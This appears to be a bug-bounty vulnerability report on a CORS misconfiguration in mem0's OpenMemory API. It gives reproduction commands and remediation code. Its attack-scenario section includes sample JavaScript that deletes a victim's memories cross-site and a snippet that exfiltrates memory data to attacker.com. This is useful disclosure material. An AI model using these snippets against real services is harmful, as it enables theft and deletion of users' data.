# Security Vulnerability Report: CORS Misconfiguration with Credentials

## Report ID
BUG-MEM0-003

## Severity
**LOW to MEDIUM**

## Vulnerability Classification
- **CWE-346**: Origin Validation Error
- **CWE-942**: Permissive Cross-domain Policy with Untrusted Domains
- **OWASP Top 10 2021**: A05:2021 – Security Misconfiguration

---

## Summary

The OpenMemory API has a **CORS (Cross-Origin Resource Sharing) misconfiguration** that allows requests from any origin (`*`) while simultaneously enabling credentials (`allow_credentials=True`). This configuration is technically invalid according to CORS specifications and creates potential security risks.

While modern browsers typically reject this configuration, it may:
- Enable **CSRF attacks** on non-compliant browsers
- Allow **unauthorized cross-origin requests** from malicious websites
- Expose the API to **cross-site attacks** if authentication is later added

---

## Affected Components

**Repository**: mem0 (https://github.com/mem0ai/mem0)
**Branch**: main
**Component**: OpenMemory API - CORS Configuration
**Version**: 1.0.0

### Affected Files:
- `/openmemory/api/main.py:15-21`

---

## Steps to Reproduce

### Prerequisites:
- OpenMemory API running (default: http://localhost:8765)
- Web browser with developer tools

### Observation Steps:

1. **Check CORS Headers**:
   ```bash
   curl -i -X OPTIONS http://localhost:8765/api/v1/memories/ \
     -H "Origin: http://malicious-site.com" \
     -H "Access-Control-Request-Method: GET"
   ```

2. **Expected Response Headers**:
   ```
   Access-Control-Allow-Origin: *
   Access-Control-Allow-Credentials: true
   Access-Control-Allow-Methods: *
   Access-Control-Allow-Headers: *
   ```

3. **Observation**: The configuration allows all origins with credentials, which is technically invalid per CORS specification

---

## Root Cause Analysis

### Vulnerable Code:

**File**: `/openmemory/api/main.py:15-21`
```python
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],           # ❌ Allows ANY origin
    allow_credentials=True,         # ❌ Allows credentials
    allow_methods=["*"],            # ❌ Allows all HTTP methods
    allow_headers=["*"],            # ❌ Allows all headers
)
```

### Security Issues:

1. **Invalid CORS Configuration**:
   - CORS spec prohibits `Access-Control-Allow-Origin: *` with `Access-Control-Allow-Credentials: true`
   - Most modern browsers will reject this configuration
   - Creates confusion about intended security posture

2. **Overly Permissive**:
   - Allows requests from ANY origin
   - Allows ALL HTTP methods (including DELETE)
   - Allows ALL headers
   - No origin validation whatsoever

3. **Future Risk**:
   - If authentication is added (to fix BUG-MEM0-001), this becomes a critical CSRF vulnerability
   - Malicious websites could make authenticated requests on behalf of users

---

## Impact Assessment

### Current Impact: **LOW**

**Why Low?**
- The API currently has NO authentication (BUG-MEM0-001)
- Without authentication, there are no credentials to steal
- No session cookies or tokens to hijack
- Most modern browsers reject this CORS configuration

### Future Impact (After Authentication Added): **HIGH to CRITICAL**

**Why Critical?**
- Would enable CSRF attacks from malicious websites
- Could allow credential theft
- Would permit unauthorized cross-origin requests
- Could enable session hijacking

### Attack Scenarios (If Authentication Added):

1. **Cross-Site Request Forgery (CSRF)**:
   ```html
   <!-- Malicious website: http://evil.com -->
   <script>
   fetch('http://localhost:8765/api/v1/memories/', {
       method: 'DELETE',
       credentials: 'include',  // Send user's cookies
       headers: {'Content-Type': 'application/json'},
       body: JSON.stringify({
           user_id: 'victim',
           memory_ids: ['all-memories']
       })
   })
   .then(() => alert('Memories deleted!'));
   </script>
   ```

2. **Data Exfiltration**:
   ```javascript
   // Malicious site reads user's memories
   fetch('http://localhost:8765/api/v1/memories/?user_id=victim', {
       credentials: 'include'
   })
   .then(r => r.json())
   .then(data => {
       // Send to attacker's server
       fetch('http://attacker.com/steal', {
           method: 'POST',
           body: JSON.stringify(data)
       });
   });
   ```

---

## Exploitability Analysis

### Current Exploitability: **LOW**
- No authentication means no credentials to exploit
- Modern browsers reject the configuration
- Limited practical attack surface

### Future Exploitability (Post-Auth): **HIGH**
- Would be trivially exploitable
- No CSRF tokens required
- All browsers would allow requests
- Automated exploitation possible

---

## Mitigation Analysis

### Current Mitigations: **NONE**

The configuration is inherently insecure:
- ❌ No origin allowlist
- ❌ Invalid CORS configuration
- ❌ No CSRF protection
- ❌ Overly permissive settings

---

## Remediation Recommendations

### Immediate Actions (P2 - Medium):

1. **Fix CORS Configuration - Option A (Recommended for Development)**:
   ```python
   # For local development only
   app.add_middleware(
       CORSMiddleware,
       allow_origins=[
           "http://localhost:3000",  # Frontend dev server
           "http://localhost:8080",  # Alternative frontend
       ],
       allow_credentials=True,
       allow_methods=["GET", "POST", "PUT", "DELETE"],
       allow_headers=["Content-Type", "Authorization"],
   )
   ```

2. **Fix CORS Configuration - Option B (Production)**:
   ```python
   # For production - use environment variable
   import os

   allowed_origins = os.getenv(
       "ALLOWED_ORIGINS",
       "https://app.mem0.ai,https://openmemory.app"
   ).split(",")

   app.add_middleware(
       CORSMiddleware,
       allow_origins=allowed_origins,
       allow_credentials=True,
       allow_methods=["GET", "POST", "PUT", "DELETE", "OPTIONS"],
       allow_headers=["Content-Type", "Authorization", "X-Request-ID"],
       max_age=600,  # Cache preflight requests
   )
   ```

3. **Remove Wildcard if Credentials Not Needed**:
   ```python
   # If credentials aren't actually needed
   app.add_middleware(
       CORSMiddleware,
       allow_origins=["*"],  # OK if allow_credentials=False
       allow_credentials=False,  # Changed to False
       allow_methods=["GET", "POST"],
       allow_headers=["Content-Type"],
   )
   ```

### When Authentication Is Added (CRITICAL):

1. **Implement CSRF Protection**:
   ```python
   from fastapi_csrf_protect import CsrfProtect
   from pydantic import BaseModel

   class CsrfSettings(BaseModel):
       secret_key: str = "your-secret-key"
       csrf_header_name: str = "X-CSRF-Token"

   @app.on_event("startup")
   async def startup():
       CsrfProtect.load_config(CsrfSettings)

   @app.post("/api/v1/memories/")
   async def create_memory(
       request: CreateMemoryRequest,
       csrf_protect: CsrfProtect = Depends(),
       db: Session = Depends(get_db)
   ):
       await csrf_protect.validate_csrf(request)
       # ... rest of function
   ```

2. **Use SameSite Cookies**:
   ```python
   from fastapi import Response

   response.set_cookie(
       key="session",
       value=session_token,
       httponly=True,
       secure=True,  # HTTPS only
       samesite="strict",  # Prevent CSRF
       max_age=3600
   )
   ```

3. **Validate Origin Header**:
   ```python
   from fastapi import Request, HTTPException

   ALLOWED_ORIGINS = ["https://app.mem0.ai"]

   async def validate_origin(request: Request):
       origin = request.headers.get("origin")
       if origin and origin not in ALLOWED_ORIGINS:
           raise HTTPException(
               status_code=403,
               detail="Origin not allowed"
           )
   ```

---

## Security Best Practices

### CORS Configuration Checklist:

✅ **DO**:
- Use explicit allowlist of origins
- Restrict to specific methods needed
- Validate Origin header server-side
- Use environment variables for configuration
- Enable CORS only for endpoints that need it
- Document why each origin is allowed

❌ **DON'T**:
- Use `allow_origins=["*"]` with `allow_credentials=True`
- Allow all methods if not needed
- Allow all headers without validation
- Hardcode allowed origins
- Enable CORS globally without review

### Example Secure Configuration:

```python
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from typing import List
import os

def get_allowed_origins() -> List[str]:
    """
    Get allowed origins from environment or return safe defaults.
    """
    env_origins = os.getenv("ALLOWED_ORIGINS", "")
    if env_origins:
        return [origin.strip() for origin in env_origins.split(",")]

    # Safe defaults for development
    return [
        "http://localhost:3000",
        "http://localhost:8080",
    ]

app = FastAPI(title="OpenMemory API")

# Secure CORS configuration
app.add_middleware(
    CORSMiddleware,
    allow_origins=get_allowed_origins(),  # Explicit allowlist
    allow_credentials=True,                # Only with allowlist
    allow_methods=["GET", "POST", "PUT", "DELETE", "OPTIONS"],  # Specific methods
    allow_headers=["Content-Type", "Authorization"],  # Specific headers
    expose_headers=["X-Request-ID"],       # Expose only needed headers
    max_age=600,                           # Cache preflight for 10 minutes
)

# Optional: Validate origin server-side for critical endpoints
from fastapi import Request, HTTPException

async def validate_request_origin(request: Request):
    """Additional origin validation for critical endpoints"""
    origin = request.headers.get("origin")
    referer = request.headers.get("referer")

    allowed = get_allowed_origins()

    if origin and origin not in allowed:
        raise HTTPException(status_code=403, detail="Forbidden origin")

    return True

# Use as dependency
@app.delete("/api/v1/memories/")
async def delete_memories(
    request: Request,
    valid: bool = Depends(validate_request_origin),
    # ... other params
):
    # Only reachable if origin is valid
    pass
```

---

## Testing Recommendations

### Test Cases:

1. **Test Rejected Origins**:
   ```bash
   # Should fail
   curl -i http://localhost:8765/api/v1/memories/ \
     -H "Origin: http://malicious-site.com" \
     -H "Cookie: session=xyz"
   ```

2. **Test Allowed Origins**:
   ```bash
   # Should succeed
   curl -i http://localhost:8765/api/v1/memories/ \
     -H "Origin: http://localhost:3000" \
     -H "Cookie: session=xyz"
   ```

3. **Test Preflight Requests**:
   ```bash
   curl -i -X OPTIONS http://localhost:8765/api/v1/memories/ \
     -H "Origin: http://localhost:3000" \
     -H "Access-Control-Request-Method: DELETE" \
     -H "Access-Control-Request-Headers: Content-Type"
   ```

---

## Timeline

- **Vulnerability Discovered**: 2025-11-06
- **Analysis Completed**: 2025-11-06
- **Report Submitted**: 2025-11-06

---

## References

- **MDN: CORS**
  https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS

- **OWASP: Cross-Site Request Forgery (CSRF)**
  https://owasp.org/www-community/attacks/csrf

- **CWE-346**: Origin Validation Error
  https://cwe.mitre.org/data/definitions/346.html

- **Fetch Standard: CORS Protocol**
  https://fetch.spec.whatwg.org/#http-cors-protocol

---

## Related Vulnerabilities

- **BUG-MEM0-001**: Missing Authentication (Currently prevents exploitation, but creates future risk)

---

## Researcher Information

Security Researcher participating in Block Open Source Bugcrowd program
Submitted via: GitHub Security Advisory / Bugcrowd platform

---

**END OF REPORT**
